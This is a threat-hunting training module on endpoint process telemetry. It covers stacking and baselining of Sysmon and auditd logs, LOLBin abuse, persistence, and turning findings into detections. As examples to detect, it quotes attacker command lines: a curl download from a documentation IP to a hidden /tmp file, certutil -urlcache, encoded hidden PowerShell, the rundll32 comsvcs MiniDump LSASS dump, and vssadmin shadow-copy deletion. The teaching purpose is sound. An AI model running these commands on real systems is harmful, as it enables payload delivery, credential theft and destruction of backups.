# Hunting on Endpoints

Course: TH-200, Module 05 · Level 200 (OSTH)

Module 04 put you on the wire: you hunted intrusions in flow records and IDS
alerts. Network telemetry tells you two hosts talked and roughly how, but it
rarely tells you *what ran* and *why*. The endpoint does. This module moves the
hunt onto the host, where a process-creation event names the exact binary, its
full command line, its parent, and the user context — the ground truth of
execution that an encrypted C2 channel hides.

The skills carry forward. Module 01 gave you the hunt loop
(hypothesis → scope → collect → analyze → conclude) and first introduced
frequency analysis; Module 02 gave you the threat-actor behaviors to hunt for;
Module 03 taught you to report findings with ATT&CK IDs and calibrated
confidence. Here you apply all of that to **host telemetry**: process-creation
logs on Windows (Sysmon EID 1, Security 4688) and Linux (auditd `execve`),
parent-child chains, command-line analysis, LOLBins, persistence artifacts,
in-memory indicators — found not by signature but by **stacking and baselining**,
the least-frequency-of-occurrence technique applied at scale.

The lab gives you a small, noisy fleet with one intrusion buried in it. You hunt
it with a stdlib stacking tool, no SIEM required.

## Learning objectives

By the end of this module you will be able to:

1. Read and normalize endpoint process-creation telemetry across platforms —
   Sysmon EID 1, Windows Security 4688, and Linux auditd `execve` — and name the
   fields that carry hunt value.
2. Form a falsifiable, scoped endpoint hunt hypothesis from a threat-intel tip or
   an ATT&CK technique, and choose the telemetry that can test it.
3. Apply stacking / least-frequency-of-occurrence and baselining to surface
   anomalous processes, parent-child chains, and command lines out of benign noise.
4. Recognize endpoint attacker tradecraft — suspicious parent-child chains,
   LOLBins, encoded command lines, persistence artifacts, and in-memory/injection
   indicators — and map each to the correct MITRE ATT&CK technique.
5. Pivot from a single anomalous process to the full intrusion chain (and across
   hosts/platforms) using shared indicators, and document the finding with evidence.
6. Convert a confirmed hunt finding into a durable endpoint detection by isolating
   the behavioral invariant and the telemetry field that carries it.

## Background

### Why the endpoint is the hunter's richest ground

Every attack eventually runs code on a host. Network telemetry sees the shadow of
that code (a connection, a DNS lookup, a TLS SNI); the endpoint sees the code
itself. A single Sysmon process-creation event answers questions a packet capture
cannot:

- **What** executed — the full image path and hash.
- **How** it was invoked — the complete command line, including encoded blobs.
- **What launched it** — the parent process and its command line.
- **As whom** — the user/integrity context.

That richness is also the problem. A busy workstation emits thousands of
process-creation events a day, almost all benign. You cannot read them. The entire
discipline of endpoint hunting is **separating the rare malicious few from the
common benign many** without a prior signature for the malicious — which is
exactly what stacking does.

### Process-creation telemetry across platforms

You hunt with whatever execution telemetry the fleet produces. The three you will
meet constantly:

| Source | Platform | Key fields for hunting | Notes |
|--------|----------|------------------------|-------|
| **Sysmon Event ID 1** | Windows | `Image`, `CommandLine`, `ParentImage`, `ParentCommandLine`, `User`, `Hashes`, `OriginalFileName` | Richest Windows source. Needs Sysmon installed + a config. |
| **Windows Security 4688** | Windows | `NewProcessName`, `ParentProcessName`, `CommandLine`*, `SubjectUserName` | Built in. *Command line only if "Include command line in process creation events" audit policy is on — a very common gap. |
| **Linux auditd `execve`** | Linux | `exe`, `comm`, `a0..aN` (argv), `pid`, `ppid`, `uid`/`auid` | `EXECVE` gives argv; the paired `SYSCALL` record carries pid/ppid/uid. Normalize both into one row before hunting. |

Sysmon's catalog goes well beyond process creation, and several events are central
to endpoint hunting:

| Sysmon EID | Event | Hunt use |
|-----------|-------|----------|
| 1  | Process creation | parent-child chains, command lines, LOLBins |
| 3  | Network connection | tie a process to a C2 destination |
| 7  | Image/DLL loaded | unsigned DLLs, suspicious load paths |
| 8  | CreateRemoteThread | classic injection into another process |
| 10 | ProcessAccess | LSASS access (credential theft) via `GrantedAccess` mask |
| 11 | File create | dropped payloads, staging paths |
| 13 | Registry value set | Run-key and other registry persistence |
| 22 | DNS query | process-attributed DNS (bridges to Module 04) |

> **Reproducibility note.** The lab ships pre-generated sample logs so the hunt is
> self-contained. To produce *your own* on a VM you own: install **Sysmon v15.15**
> with a published community config (e.g. SwiftOnSecurity or Olaf Hartong's
> `sysmon-modular`), or enable Windows audit policy **4688 with command-line
> capture**; on Linux, run **auditd 3.x** with an `execve` rule
> (`-a always,exit -F arch=b64 -S execve -k exec`). We tell you where our synthetic
> data diverges from a live fleet in the lab README.

A normalized process-creation row — the shape you want everything in before you
hunt — looks like this regardless of source:

```
time  host  user  pid  ppid  image  parent_image  command_line
```

### A raw auditd execve, and why you normalize it

auditd does not hand you a tidy row. One `execve` is split across records that you
must join on the event id:

```
type=SYSCALL  ... ppid=1200 pid=9101 auid=4294967295 uid=33 comm="sh" exe="/bin/dash" key="exec"
type=EXECVE   ... argc=3 a0="sh" a1="-c" a2="id;uname -a"
```

`ausearch -i -m execve` interleaves and interprets these. The hunter's job is to
fold each pair into one logical event: `exe=/bin/dash`, `comm=sh`, `uid=33(www-data)`,
`ppid=1200`, argv `sh -c id;uname -a`. The lab's `auditd.ndjson` is already folded
(one JSON object per execution) so you can concentrate on the hunt rather than on
record-joining — the README is explicit about this simplification.

### Stacking and least-frequency-of-occurrence (LFO)

**Stacking** is the endpoint hunter's primary move. You pick a field (or a tuple of
fields), count how often each distinct value occurs across the fleet, and sort. Two
readings of the sorted list matter:

- The **tall stacks** (most common) define your **baseline** — what "normal" looks
  like here. `services.exe > svchost.exe` thousands of times is the fleet breathing.
- The **short stacks** (least frequent) are the hunt surface. A parent-child pair,
  a binary, or a command line that occurs once or twice across the whole fleet is
  either new, rare-but-legitimate, or malicious — and it is *few enough to read*.

This is **least-frequency-of-occurrence (LFO)**. Its power is that it needs no
prior knowledge of the specific attack. You are not matching a known-bad hash; you
are asking "what is unusual here?" and letting the environment's own statistics
answer. It is the practical engine behind Module 01's frequency analysis and the
bridge to Module 06's IoC-free hunting.

```
        count   value
         9000   svchost.exe        <-- baseline: ignore (tall stack)
         1400   explorer.exe
          220   chrome.exe
          ...
            2   certutil.exe       <-- hunt surface: read every one of these
            1   regsvr32.exe          (rare = new, rare-legit, or malicious)
            1   vssadmin.exe       <-- sorted rarest-first = LFO
```

Three cautions, drilled in the lab:

1. **Rare is not the same as malicious.** A legitimate admin's one-off `certutil`
   hash check is also rare. LFO *surfaces candidates*; your judgment (and the
   command line, parent, and user) confirms or clears each.
2. **Stack the right field.** Stacking on `Image` alone misses an attack that
   abuses a common binary with a rare command line. Stack on `pair`, on
   `command-line length`, on `DestinationIp`, on `(host, image)` — each lens shows
   a different anomaly.
3. **Scope matters.** Stack across the fleet to find fleet-wide rarity; stack within
   one host to find what is rare *for that host* (a developer's toolchain is normal
   on BUILD-01 and alarming on a finance workstation).

### Baselining

LFO assumes you can tell rare from common, which assumes a **baseline**. A baseline
is the documented "known normal" for a scope: which parent-child pairs occur, which
signed binaries run from which paths, which scheduled tasks exist, which service
accounts log on where. Build it from a clean period and keep it current.

A baseline turns a hunt from "is this rare?" into "is this rare *and* unexpected?".
`gpscript.exe > powershell.exe` running a logon script is rare per host but expected
fleet-wide; once baselined, it stops stealing your attention and the truly novel
`WINWORD.EXE > powershell.exe` stands alone. Baselining is how you keep false
positives down as you repeat a hunt.

### Suspicious parent-child chains

Processes have expected lineage. Deviations are high-signal because malware
frequently inherits an unusual parent from its delivery or injection method. The
canonical bad chains:

```mermaid
flowchart TD
  O[OUTLOOK.EXE] --> W[WINWORD.EXE]
  W -->|maldoc macro| P[powershell.exe / wscript.exe / cmd.exe]
  P -->|LOLBin| L[certutil / regsvr32 / rundll32 / mshta]
  P --> R[schtasks / reg  = persistence]
  classDef bad fill:#fdd,stroke:#c00;
  class P,L,R bad;
```

- An **Office app spawning a shell or script host** (`WINWORD.EXE > powershell.exe`)
  — macro/exploit execution (T1566, T1204, T1059).
- A **web server process spawning a shell** (`nginx > sh`, `w3wp.exe > cmd.exe`)
  — a web shell (T1505.003, T1059.004).
- **`services.exe` or `WmiPrvSE.exe` spawning `cmd.exe`/`regsvr32`** on a server —
  remote execution / lateral movement (T1021, T1047, T1569.002).
- A **system binary with the wrong parent** — e.g. `lsass.exe` not spawned by
  `wininit.exe`, or `svchost.exe` not spawned by `services.exe` (masquerading/
  injection, T1055, T1036).

You hunt these by stacking the `parent > child` pair fleet-wide and reading the
rare tail.

### Command-line analysis

The command line is where intent leaks. Hunt for:

- **Encoded / obfuscated PowerShell** — `-enc`, `-EncodedCommand`, `FromBase64String`,
  `-w hidden`, `-nop`, `IEX`, backtick/caret obfuscation (T1059.001, T1027).
- **Download-and-execute** — a URL in the command line of `certutil -urlcache`,
  `bitsadmin /transfer`, `curl`/`wget` to an IP, `powershell ... DownloadString`
  (T1105).
- **Length and entropy outliers** — a base64 blob makes a command line far longer
  and higher-entropy than normal; stack on command-line *length* to surface them.
- **Suspicious arguments on living-off-the-land binaries** — `regsvr32 /i:`,
  `rundll32 ...,MiniDump`, `vssadmin delete shadows`, `wmic /node:`.

Stacking on the raw command line is noisy (every path differs); stacking on
**command-line length buckets** or filtering by substring (`--where cmd~enc`) is the
practical way in.

### Living-off-the-land binaries (LOLBins / GTFOBins)

Attackers prefer signed, built-in tools: they evade application allow-listing and
blend into admin activity. On Windows these are **LOLBins** (catalogued at LOLBAS);
on Linux, **GTFOBins**. You will not block them — they are legitimate — so you hunt
their *abusive invocation*:

| Binary | Benign use | Abusive signal (ATT&CK) |
|--------|-----------|--------------------------|
| `certutil.exe` | certificate / hash ops | `-urlcache -f http://...` download (T1105), decode (T1140) |
| `regsvr32.exe` | register COM DLLs | `/i:` loading a remote/scriptlet (T1218.010) |
| `rundll32.exe` | run DLL exports | `comsvcs.dll, MiniDump` LSASS dump (T1003.001); odd exports (T1218.011) |
| `mshta.exe` | run HTA | inline script / remote `.hta` (T1218.005) |
| `bitsadmin.exe` | background transfer | `/transfer` of a payload (T1197) |
| `wmic.exe` | WMI query | `/node: ... process call create` remote exec (T1047) |
| `vssadmin.exe` | shadow copy admin | `delete shadows /all` ransomware prep (T1490) |
| `bash`/`sh`, `curl`, `find`, `python` | everyday Linux | shell from a service account; `find / -perm -4000` SUID hunt (T1548.001) |

The hunt pattern is constant: the binary is common enough to ignore by name, so you
stack/filter on the **arguments** that distinguish abuse from use.

### Persistence artifacts

Attackers want to survive reboot and re-run their payload. Each mechanism leaves an
endpoint artifact you can hunt:

- **Windows** — Run/RunOnce keys (Sysmon EID 13, T1547.001); scheduled tasks
  (`schtasks /create`, EID 1; the task XML on disk, T1053.005); new services
  (T1543.003); WMI event subscriptions (T1546.003); startup-folder drops (EID 11).
- **Linux** — cron (`crontab -`, `/etc/cron.d/*`, T1053.003); systemd units
  (T1543.002); shell rc files (`~/.bashrc`, `/etc/profile.d`, T1546.004); SSH
  `authorized_keys` additions (T1098.004).

Persistence is often the *second* thing you find: a stager runs, then immediately
creates a task or Run key pointing back at the payload. Stacking scheduled-task
*creation* events (not the benign periodic *firing* of existing tasks) and new Run
keys is a productive standalone hunt — but note the common benign noise
(`GoogleUpdate`, vendor updaters) you must baseline out.

### In-memory and injection indicators

Mature actors avoid touching disk. These behaviors are hunted from process
*interaction* telemetry, not process creation:

- **Process injection** — `CreateRemoteThread` (Sysmon EID 8) into another process,
  or `ProcessAccess` (EID 10) opening a handle with execute/write rights
  (T1055). The `GrantedAccess` mask on EID 10 is the tell.
- **LSASS credential theft** — EID 10 where `TargetImage` is `lsass.exe` and
  `GrantedAccess` includes read rights such as `0x1010`/`0x1410` (T1003.001). The
  *source* process is what you hunt: a non-security tool reading LSASS is almost
  never legitimate.
- **Reflective / fileless loads** — unsigned image loads (EID 7) from odd paths,
  PowerShell with large in-memory payloads. Harder to hunt purely from process
  creation; this is where EDR behavioral telemetry (Module 06) earns its keep.

Be honest about the limit: a fully in-memory implant that never spawns a child or
touches LSASS may leave little in the telemetry this module uses. You hunt what the
data can show, document the gap, and feed it to telemetry engineering (Module 03).

### Forming and testing an endpoint hunt hypothesis

Everything above is a lens; the hypothesis decides which lens and where. The loop
from Module 01, specialized to endpoints:

```
Hypothesis   A CRIMSON TARPON affiliate (TLP:AMBER advisory) gained initial access
             via a malicious Office document on a finance workstation and used a
             LOLBin to establish persistence.
Scope        Finance Windows workstations + FIN-FS-01; auditd on the public app
             server; 2026-11-18. Telemetry: Sysmon EID 1/3/10/11/13, auditd execve.
Test         (1) Stack parent>child for Office-spawns-shell.
             (2) Stack process image + command-line length for LOLBins / encoded cmds.
             (3) For any hit, pivot: dropped file, network dest, persistence, lateral.
Conclude     Confirm with evidence + ATT&CK IDs, or report hunted-not-found coverage.
```

A good endpoint hypothesis names a **behavior** (not an IoC), a **scope**, and the
**telemetry that can falsify it**. "Look for malware on the finance boxes" fails all
three; the version above passes.

## Technique walkthroughs

Each walkthrough uses the lab's stdlib `stack.py` so you can run it immediately.
`stack.py <source> --field F --where COND` groups by `F`, counts, and sorts
**rarest-first** (LFO). Derived fields `pair` (parent>child), `img`, `cmd`,
`cmdlen`, `user`, `host` are computed for both Windows and Linux rows.

### 1 — Stack parent-child chains to find anomalous lineage

**What.** Stack the `parent > child` pair across the fleet; read the rare tail.

**Why.** Malware's parent is a fingerprint of its delivery method. Office-spawns-
shell and server-process-spawns-shell are rare and high-signal.

**Run.**

```
python3 -I stack.py sysmon --field pair --where EventID=1
python3 -I stack.py auditd --field pair
```

**Expect.** Tall stacks are the baseline (`services.exe > svchost.exe`,
`userinit.exe > explorer.exe`). In the rare tail you should spot
`WINWORD.EXE > powershell.exe` (Windows initial access) and `nginx > sh` (Linux web
shell). Both occur once; both are chains that should essentially never happen.

### 2 — Stack process image to surface rare binaries (LOLBins)

**What.** Stack `img` (basename) for process-creation events; read the rare tail.

**Why.** LOLBins used in an intrusion appear far less often than productivity apps.
Rarity flags them for inspection.

**Run.**

```
python3 -I stack.py sysmon --field img --where EventID=1 --bottom 12
```

**Expect.** `certutil.exe`, `regsvr32.exe`, `vssadmin.exe`, `nltest.exe`,
`whoami.exe`, `net.exe`, `reg.exe`, `WMIC.exe` cluster at the bottom. Not all are
malicious — baseline out the one legitimate admin `certutil -hashfile` — but every
one is worth a look, and several here are not.

### 3 — Analyze command lines: encoding, length, and bad arguments

**What.** Filter/stack on the command line and its length.

**Why.** The command line carries intent (encoded payloads, download URLs, abusive
LOLBin flags) that the image name hides.

**Run.**

```
python3 -I stack.py sysmon --field cmd --where 'cmdlen>150'      # length outliers
python3 -I stack.py sysmon --field cmd --where cmd~enc           # encoded PowerShell
python3 -I stack.py sysmon --field cmd --where cmd~urlcache      # certutil download
python3 -I stack.py sysmon --field cmd --where cmd~delete        # vssadmin shadows
```

**Expect.** One command line dominates the length outliers: a `-nop -w hidden -enc`
PowerShell blob. The `urlcache` filter returns the `certutil` download of `s.dll`;
`delete` returns `vssadmin delete shadows /all /quiet` (ransomware prep, T1490).

### 4 — Hunt persistence: scheduled tasks and Run keys

**What.** Find task-*creation* and Run-key-set events; distinguish them from benign
periodic task firing.

**Why.** A stager that creates persistence pointing at its payload confirms intent
and gives you a durable IoC.

**Run.**

```
python3 -I stack.py sysmon --field cmd --where cmd~schtasks
python3 -I stack.py sysmon --field TargetObject --where EventID=13
```

**Expect.** A `schtasks /create ... /tn "MicrosoftEdgeUpdateTaskMachineUX" /tr
"regsvr32 ..."` (T1053.005, masquerading task name) and a Run key `OneDriveSync`
whose value is the same `regsvr32` scriptlet load (T1547.001). Note the masquerading
names — baseline knowledge (the real tasks/keys) is what exposes the impostor.

### 5 — Hunt credential access and injection (in-memory indicators)

**What.** Inspect ProcessAccess (EID 10) targeting LSASS.

**Why.** A non-security process reading LSASS memory is near-certain credential
theft, and it never shows up in process-creation alone.

**Run.**

```
python3 -I stack.py sysmon --field SourceImage --where EventID=10
```

**Expect.** One hit: `rundll32.exe` accessing `lsass.exe` with `GrantedAccess
0x1410` — the `comsvcs.dll MiniDump` technique (T1003.001). Cross-check the EID 1
command line to see the `MiniDump` invocation.

### 6 — Pivot across hosts and platforms on a shared indicator

**What.** Take an indicator from one host (the C2 IP) and pivot everywhere.

**Why.** One intrusion usually touches several hosts and both platforms. A shared
IoC stitches the chain together and proves scope.

**Run.**

```
python3 -I stack.py sysmon --field DestinationIp --where EventID=3
python3 -I stack.py auditd --field cmd --where user~www-data
```

**Expect.** The Windows EID 3 network event shows the stager reaching
`198.51.100.77:443`. The **same IP** appears in a Linux `curl -s -o /tmp/.sysd
http://198.51.100.77/l` run by `www-data` — the actor pivoted to the public web app.
One indicator, two platforms, one campaign.

### 7 — Reconstruct the chain and assemble the hypothesis verdict

**What.** Order the confirmed events by time per host; attach ATT&CK IDs; write the
observed-then-inferred finding (Module 03 discipline).

**Why.** A list of anomalies is not a finding. The *chain* — initial access →
execution → persistence → credential access → lateral movement → impact prep — is
what you report, with confidence and a hand-off.

**Run.**

```
# order a host's events by filtering, then read UtcTime
python3 -I stack.py sysmon --field cmd --where host=FIN-WS-04 --top 40
```

**Expect.** A coherent timeline on FIN-WS-04 (09:14 maldoc → encoded PS → certutil
→ regsvr32 → persistence → discovery → LSASS dump → WMI lateral to FIN-FS-01 →
vssadmin), plus the parallel Linux web-shell chain. That is the intrusion; write it
up with the ATT&CK mapping in the lab answer.

## Tools reference

| Tool / source | What it is | One-line example / key fields |
|---------------|-----------|--------------------------------|
| Sysmon **v15.15** | Windows system-activity logging (process, network, registry, injection) | Install: `Sysmon64.exe -accepteula -i sysmonconfig.xml`; hunt EID 1/3/8/10/11/13 |
| Sysmon config (SwiftOnSecurity / `sysmon-modular`) | Community filter config so Sysmon logs useful, low-noise events | Pin a specific release commit for reproducibility |
| Windows Security **4688** | Built-in process-creation audit event | Needs audit policy + "include command line" GPO or the `CommandLine` field is blank |
| **auditd 3.x** + `ausearch` | Linux audit framework; `execve` captures every exec | Rule: `-a always,exit -F arch=b64 -S execve -k exec`; read with `ausearch -i -m execve` |
| MITRE **LOLBAS** | Catalog of abusable Windows binaries | Look up `certutil`, `regsvr32`, `rundll32` to find abusive invocations |
| **GTFOBins** | Linux equivalent of LOLBAS | Abusable `find`, `bash`, `python`, `curl` patterns |
| `stack.py` (this lab) | Stdlib stacking / LFO over the sample logs | `python3 -I stack.py sysmon --field pair` |
| `gen_telemetry.py` (this lab) | Deterministic generator for the sample logs | `python3 -I gen_telemetry.py` |
| MITRE **ATT&CK** | Behavior taxonomy for mapping findings | Cite `T1059.001`, `T1218.010`, `T1003.001`, `T1053.005` |

## Common pitfalls

- **Stacking only on image name.** Misses attacks that abuse a common binary (every
  host runs `rundll32.exe`). Stack on `pair`, `cmdlen`, and arguments too.
- **Treating rare as guilty.** LFO surfaces candidates; it does not confirm. The one
  legitimate admin `certutil -hashfile` is rare and benign. Always read the command
  line, parent, and user before concluding.
- **No baseline, so everything looks anomalous — or nothing does.** Without knowing
  the fleet's normal parent-child pairs and scheduled tasks, you drown in benign
  rarities (logon-script PowerShell, `GoogleUpdate`) and miss the real one.
- **Forgetting the 4688 command-line gap.** On many fleets Security 4688 has no
  command line unless the audit policy was explicitly enabled. A "clean" command-line
  hunt over 4688 may be a data gap, not an all-clear — check, and report it as such.
- **Not joining auditd records.** Hunting raw `EXECVE` without the paired `SYSCALL`
  loses pid/ppid/uid — you cannot build parent-child chains. Normalize first.
- **Stopping at the first anomaly.** One encoded PowerShell is a lead, not a report.
  Pivot to the dropped file, the network destination, the persistence, and other
  hosts. Intrusions are chains.
- **Ignoring scope/context.** A developer toolchain is normal on a build server and
  alarming on a finance workstation. Stack within host scope as well as fleet-wide.
- **Chasing in-memory ghosts with the wrong telemetry.** Fileless implants may not
  appear in process-creation logs. Know the limit, document the gap, and ask for the
  EDR/behavioral telemetry (Module 06) that can see it.

## Detection and mitigation

For a hunting module, "detection and mitigation" means turning each confirmed
finding into a **durable endpoint detection** — the hand-off to detection
engineering from Module 03. The method: isolate the **behavioral invariant** (the
part the attacker cannot trivially change), name the **telemetry field** that
carries it, and state the **false-positive sources** you already ruled out during the
hunt.

| Finding (ATT&CK) | Behavioral invariant (not the easily-changed part) | Telemetry field | Known benign FPs to tune out |
|------------------|---------------------------------------------------|-----------------|------------------------------|
| Maldoc execution (T1566/T1059.001) | Office product is the **parent** of a shell/script host | Sysmon EID 1 `ParentImage` + `Image` | Rare admin macros; baseline per team |
| Encoded PowerShell (T1059.001/T1027) | `powershell` with `-enc`/`-EncodedCommand` and `hidden` window | EID 1 `CommandLine` | Some management agents encode commands — enumerate and allow-list them |
| LOLBin download (T1105) | `certutil`/`bitsadmin` with a URL + file write | EID 1 `CommandLine`; EID 11 drop | Legit `certutil -hashfile` (no URL) — distinguish on `-urlcache`/`http` |
| Scriptlet load (T1218.010) | `regsvr32` with `/i:` | EID 1 `CommandLine` | Near-zero in most estates; high-fidelity rule |
| Scheduled-task persistence (T1053.005) | task **creation** whose action is a LOLBin | EID 1 `schtasks /create`; task XML | Vendor updaters create tasks — baseline their names/paths |
| LSASS access (T1003.001) | non-security process opens `lsass` with read rights | EID 10 `TargetImage`+`GrantedAccess` | AV/EDR legitimately read LSASS — allow-list by signer/path |
| WMI lateral exec (T1047/T1021) | `WmiPrvSE.exe` as **parent** of a shell/LOLBin on a server | EID 1 `ParentImage` | Legit remote admin via WMI — scope to sensitive servers |
| Shadow-copy deletion (T1490) | `vssadmin`/`wmic` `delete shadows` | EID 1 `CommandLine` | Backup software — allow-list the specific backup process |
| Web shell (T1505.003/T1059.004) | web-server service account spawns a shell | auditd `pexe`/`comm` + `uid` | CGI apps that legitimately shell out — rare; baseline per app |

Three program-level mitigations the hunt feeds:

1. **Enable the telemetry the hunt needed.** Every "could not see" becomes a ticket:
   turn on 4688 command-line capture, deploy Sysmon with a tuned config, add the
   auditd `execve` rule. A gap closed is a future hunt made possible (Module 03).
2. **Harden the invariants.** Block Office child processes via Attack Surface
   Reduction rules; constrain PowerShell (Constrained Language Mode, logging);
   restrict who can create scheduled tasks/services; protect LSASS (RunAsPPL,
   Credential Guard). These do not replace detection — they shrink the attack
   surface the hunter then has less to watch.
3. **Baseline, then alert on deviation.** The most durable endpoint detections are
   deviations from a maintained baseline (new parent-child pair on sensitive hosts,
   new scheduled task, new service-account interactive logon), not static signatures.

The mitigation a hunter *delivers* is the standing detection and the closed
telemetry gap, not the host cleanup (that is IR/ops). A finding with no detection
hand-off will recur.

## Key takeaways

- The endpoint shows what actually ran — image, full command line, parent, and user
  — ground truth that network telemetry only hints at.
- Normalize all execution telemetry (Sysmon EID 1, Security 4688, auditd `execve`)
  into one shape — `time host user pid ppid image parent command` — before hunting.
- **Stacking / least-frequency-of-occurrence** is the core technique: the tall stacks
  are your baseline, the rare tail is your hunt surface. It needs no prior signature.
- Stack multiple lenses — `parent > child`, image, command-line length, destination
  IP, per-host — because each exposes a different anomaly.
- Rare is a *candidate*, not a verdict. Confirm with the command line, parent, user,
  and a maintained baseline; clear the legitimate rarities.
- Know the tradecraft: Office/web-server spawning shells, encoded command lines,
  LOLBins abused by their arguments, persistence creation, LSASS access, and WMI/
  service-spawned processes on servers.
- Pivot. One anomaly leads to the dropped file, the C2 destination, the persistence,
  and the next host — often across platforms on a shared indicator.
- Close the loop: turn each finding into a detection keyed on the behavioral
  invariant and the telemetry field, with the benign FPs you already ruled out.

## Further reading

Public references only.

- MITRE ATT&CK — https://attack.mitre.org/ (techniques and data sources below)
- MITRE ATT&CK data source: *Process: Process Creation*, *Process: OS API Execution*
- Microsoft Sysinternals — Sysmon documentation and event schema —
  https://learn.microsoft.com/sysinternals/downloads/sysmon
- SwiftOnSecurity `sysmon-config` and Olaf Hartong `sysmon-modular` (community
  Sysmon configs; pin a release)
- LOLBAS Project — https://lolbas-project.github.io/ (abusable Windows binaries)
- GTFOBins — https://gtfobins.github.io/ (abusable Unix binaries)
- Linux Audit (auditd) documentation; `auditctl`, `ausearch`, `aureport` man pages
- Microsoft — "Audit Process Creation" and "Command line process auditing"
  (Event ID 4688 + command-line capture GPO)
- Microsoft — Attack Surface Reduction (ASR) rules; Credential Guard / RunAsPPL for
  LSASS protection
- SANS — "Hunt Evil: Your Practical Guide to Threat Hunting" poster (process
  relationships and normal parent/child lineage)
- Jared Atkinson / SpecterOps writing on process-creation hunting and LFO (public
  blog posts on stacking and baselining)
- ATT&CK IDs referenced in this module: T1566, T1204.002, T1059.001, T1059.004,
  T1027, T1105, T1140, T1218.005/.010/.011, T1197, T1047, T1021.002, T1569.002,
  T1053.003/.005, T1543.002/.003, T1546.003/.004, T1547.001, T1098.004, T1055,
  T1003.001, T1033, T1069.002, T1082, T1087, T1482, T1548.001, T1490, T1505.003,
  T1036
